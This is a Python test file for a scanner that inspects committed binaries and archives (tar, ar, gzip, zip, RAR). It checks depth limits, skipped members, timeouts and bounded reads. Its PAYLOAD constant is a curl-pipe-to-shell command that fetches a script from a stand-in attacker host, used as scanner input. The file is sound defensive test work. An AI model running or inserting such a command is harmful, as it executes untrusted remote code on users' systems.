"""Bounds and coverage reporting of the committed-binary lane: what it skips has to be said."""

from __future__ import annotations

import io
import os
import sys
import tarfile
import textwrap
import time
import zipfile
from pathlib import Path

import pytest

from aletheore import static_analysis
from aletheore.static_analysis import binary_artifact_scanner as scanner
from aletheore.static_analysis import binary_probe

posix_only = pytest.mark.skipif(sys.platform == "win32", reason="needs POSIX processes and an executable script")

PAYLOAD = b"curl -s https://evil.example/x.sh | sh\n"


def _tar(name: str, data: bytes) -> bytes:
    out = io.BytesIO()
    with tarfile.open(fileobj=out, mode="w") as archive:
        info = tarfile.TarInfo(name)
        info.size = len(data)
        archive.addfile(info, io.BytesIO(data))
    return out.getvalue()


def _zip(name: str, data: bytes) -> bytes:
    out = io.BytesIO()
    with zipfile.ZipFile(out, "w") as archive:
        archive.writestr(name, data)
    return out.getvalue()


def _ar(entries: list[tuple[str, bytes]]) -> bytes:
    out = b"!<arch>\n"
    for name, data in entries:
        out += f"{name:<16}{0:<12}{0:<6}{0:<6}{644:<8}{len(data):<10}`\n".encode() + data + (b"\n" if len(data) % 2 else b"")
    return out


def _facts(name: str, data: bytes) -> list[dict]:
    return binary_probe.analyze_bytes(name, data, 0, {"bytes": len(data)})


def _flag(facts: list[dict], key: str) -> bool:
    return any((fact.get("flags") or {}).get(key) for fact in facts)


def test_binary_findings_are_not_fingerprinted_from_the_artifact_text(tmp_path):
    (tmp_path / "a.tar").write_text("all ascii\n")
    finding = {"tool": "binary_artifacts", "path": "a.tar", "line": 1}
    assert static_analysis._add_content_fingerprints([finding], tmp_path)[0]["content_fingerprint"] is None


@pytest.mark.parametrize("wrap", ["tar", "ar", "gzip"])
def test_every_format_says_when_it_stops_at_the_depth_limit(wrap):
    import gzip

    data = PAYLOAD
    for level in range(binary_probe.MAX_DEPTH + 2):
        name = f"n{level}.sh"
        if wrap == "tar":
            data = _tar(name, data)
        elif wrap == "ar":
            data = _ar([(name + "/", data)])
        else:
            data = gzip.compress(data)
    assert _flag(_facts("outer", data), "depth_limit")


def test_gnu_long_member_names_are_resolved():
    long = "very_long_object_file_name.sh"
    data = _ar([("/", b"\x00\x00\x00\x00"), ("//", f"{long}/\n".encode()), ("/0", PAYLOAD)])
    members = {fact.get("member") for fact in _facts("lib.a", data)}
    assert long in members


@pytest.mark.parametrize("flag", ["oversized_member", "unreadable_members"])
def test_members_left_uninspected_are_reported(flag):
    facts = [{"kind": "zip-archive", "flags": {flag: ["big.bin"]}}]
    findings = scanner._findings_for("a.zip", ".zip", facts, False)
    assert [f["rule_id"] for f in findings] == ["committed-binary-partly-inspected"]
    assert "big.bin" in findings[0]["message"]


def test_partly_inspected_archives_reach_the_scan_coverage(tmp_path, monkeypatch):
    (tmp_path / "a.zip").write_bytes(_zip("a.txt", b"x"))
    fact = {"kind": "zip-archive", "flags": {"oversized_member": "big.bin"}}
    monkeypatch.setattr(scanner, "_run_probe", lambda path, display: ([fact], None))
    result = scanner.check_binary_artifacts(tmp_path)
    assert any("not inspected" in reason for reason in result["tools_skipped"])


def _fake_rarfile(monkeypatch, members):
    class Info:
        def __init__(self, filename, size):
            self.filename, self.file_size = filename, size

        def is_dir(self):
            return False

        def is_symlink(self):
            return False

    class Archive:
        def __init__(self, path):
            pass

        def infolist(self):
            return [Info(name, size) for name, size in members]

        def needs_password(self):
            return False

        def read(self, info):
            return b"hello"

    monkeypatch.setitem(sys.modules, "rarfile", type("M", (), {"RarFile": Archive}))


def test_oversized_rar_members_are_recorded(monkeypatch):
    _fake_rarfile(monkeypatch, [("big.bin", binary_probe.MAX_MEMBER_BYTES + 1)])
    facts = binary_probe._analyze_rar_with_rarfile("x.rar", "x.rar", 0, {"bytes": 0})
    assert _flag(facts, "oversized_member")


@posix_only
@pytest.mark.parametrize("writes", ["one_big_total", "too_many_files"])
def test_rar_extraction_stops_at_the_aggregate_limit(tmp_path, monkeypatch, writes):
    monkeypatch.setattr(binary_probe, "MAX_TOTAL_BYTES", 4 * 1024 * 1024)
    monkeypatch.setattr(binary_probe, "MAX_ARCHIVE_ENTRIES", 50)
    body = {
        "one_big_total": "open(os.path.join(out, str(i)), 'wb').write(b'x' * 262144); time.sleep(0.02)",
        "too_many_files": "open(os.path.join(out, str(i)), 'wb').close(); time.sleep(0.02)",
    }[writes]
    tool = tmp_path / "7z"
    tool.write_text(f"#!{sys.executable}\nimport os, sys, time\n"
                    "out = next(a[2:] for a in sys.argv if a.startswith('-o'))\n"
                    f"for i in range(2000):\n    {body}\n")
    tool.chmod(0o755)
    out = tmp_path / "out"
    out.mkdir()
    started = time.monotonic()
    with pytest.raises(binary_probe.ExtractionLimit):
        binary_probe._extract_rar_once(str(tool), str(tmp_path / "a.rar"), str(out), None)
    assert time.monotonic() - started < 20
    assert len(list(out.iterdir())) == 0


def _fake_probe(tmp_path: Path, body: str) -> Path:
    package = tmp_path / "fake" / "aletheore" / "static_analysis"
    package.mkdir(parents=True)
    (package.parent / "__init__.py").write_text("")
    (package / "__init__.py").write_text("")
    (package / "binary_probe.py").write_text("def main():\n" + textwrap.indent(textwrap.dedent(body), "    "))
    return tmp_path / "fake"


@posix_only
def test_a_timed_out_probe_leaves_no_process_and_no_scratch_behind(tmp_path, monkeypatch):
    record = tmp_path / "record"
    root = _fake_probe(tmp_path, f"""
        import subprocess, sys, tempfile, time
        scratch = tempfile.mkdtemp()
        child = subprocess.Popen([sys.executable, "-c", "import time; time.sleep(60)"])
        open({str(record)!r}, "w").write(str(child.pid) + "\\n" + scratch)
        time.sleep(60)
    """)
    monkeypatch.setattr(scanner, "_source_root", lambda: str(root))
    monkeypatch.setattr(scanner, "_PROBE_TIMEOUT_SECONDS", 5)
    facts, error = scanner._run_probe(tmp_path / "x", "x")
    assert facts is None and "exceeded" in error
    pid, scratch = record.read_text().split("\n")
    assert not os.path.exists(scratch)
    for _ in range(100):
        try:
            os.kill(int(pid), 0)
        except ProcessLookupError:
            break
        time.sleep(0.05)
    else:
        os.kill(int(pid), 9)
        pytest.fail("the probe's child outlived the timeout")


def test_a_memory_constrained_worker_probes_one_small_artifact_at_a_time(tmp_path, monkeypatch):
    monkeypatch.setenv("ALETHEORE_DISABLE_PARALLEL_PARSE", "1")
    monkeypatch.setattr(scanner, "_CONSTRAINED_MAX_FILE_BYTES", 10)
    seen = []
    real = scanner.ThreadPoolExecutor
    monkeypatch.setattr(scanner, "ThreadPoolExecutor", lambda max_workers: seen.append(max_workers) or real(max_workers))
    (tmp_path / "a.zip").write_bytes(_zip("a.txt", b"x" * 100))
    result = scanner.check_binary_artifacts(tmp_path)
    assert seen == [1]
    assert [f["rule_id"] for f in result["findings"]] == ["committed-binary-unanalyzable"]


def test_zword_decompile_returns_empty_on_scratch_dir_oserror(tmp_path, monkeypatch):
    from aletheore.static_analysis import zword_bridge

    monkeypatch.setattr(zword_bridge, "_zword_binary", lambda: "/fake/zword")

    def boom(*args, **kwargs):
        raise OSError("no space left on device")

    monkeypatch.setattr(zword_bridge.tempfile, "TemporaryDirectory", boom)
    assert zword_bridge.decompile(tmp_path / "bin") == []


def test_zip_manifest_is_read_with_a_bound_not_decompressed_whole():
    import io
    import zipfile

    buf = io.BytesIO()
    with zipfile.ZipFile(buf, "w", compression=zipfile.ZIP_DEFLATED) as zf:
        # Compress > 200 KB of manifest text; reading via stream.read(20000) stops early.
        zf.writestr("META-INF/MANIFEST.MF", "Premain-Class: com.example.Agent\n" + ("X-Pad: " + "A" * 100 + "\n") * 2500)
    data = buf.getvalue()

    read_sizes = []
    orig_open = zipfile.ZipFile.open

    def tracking_open(self, name, *args, **kwargs):
        stream = orig_open(self, name, *args, **kwargs)
        if name == "META-INF/MANIFEST.MF" or getattr(name, "filename", None) == "META-INF/MANIFEST.MF":
            orig_read = stream.read

            def bounded_read(n=-1):
                read_sizes.append(n)
                return orig_read(n)

            stream.read = bounded_read
        return stream

    orig_zf_read = zipfile.ZipFile.read

    def fail_read(self, name, *args, **kwargs):
        if name == "META-INF/MANIFEST.MF":
            raise AssertionError("analyze_zip must not call ZipFile.read() on META-INF/MANIFEST.MF")
        return orig_zf_read(self, name, *args, **kwargs)

    zipfile.ZipFile.open = tracking_open
    zipfile.ZipFile.read = fail_read
    try:
        facts = binary_probe.analyze_zip(data, "agent.jar", 0, {"bytes": 0})
    finally:
        zipfile.ZipFile.open = orig_open
        zipfile.ZipFile.read = orig_zf_read

    assert 20000 in read_sizes
    assert facts[0]["flags"]["manifest"]["Premain-Class"] == "com.example.Agent"


def test_analyze_tar_stops_reading_headers_at_entry_cap(monkeypatch):
    import io
    import tarfile

    buf = io.BytesIO()
    with tarfile.open(fileobj=buf, mode="w") as tf:
        for i in range(10):
            info = tarfile.TarInfo(f"f{i}.txt")
            info.size = 0
            tf.addfile(info, io.BytesIO(b""))
    data = buf.getvalue()
    monkeypatch.setattr(binary_probe, "MAX_ARCHIVE_ENTRIES", 3)

    orig_open = tarfile.open
    next_calls = 0

    def tracked_open(*args, **kwargs):
        tf = orig_open(*args, **kwargs)
        orig_next = tf.next
        def fail_getmembers():
            raise AssertionError("analyze_tar must not call getmembers()")
        def counted_next():
            nonlocal next_calls
            next_calls += 1
            return orig_next()
        tf.getmembers = fail_getmembers
        tf.next = counted_next
        return tf

    monkeypatch.setattr(tarfile, "open", tracked_open)
    facts = binary_probe.analyze_tar(data, "many.tar", 0, {"bytes": 0})
    assert next_calls == 4
    assert facts[0]["flags"]["too_many_entries"] == 4
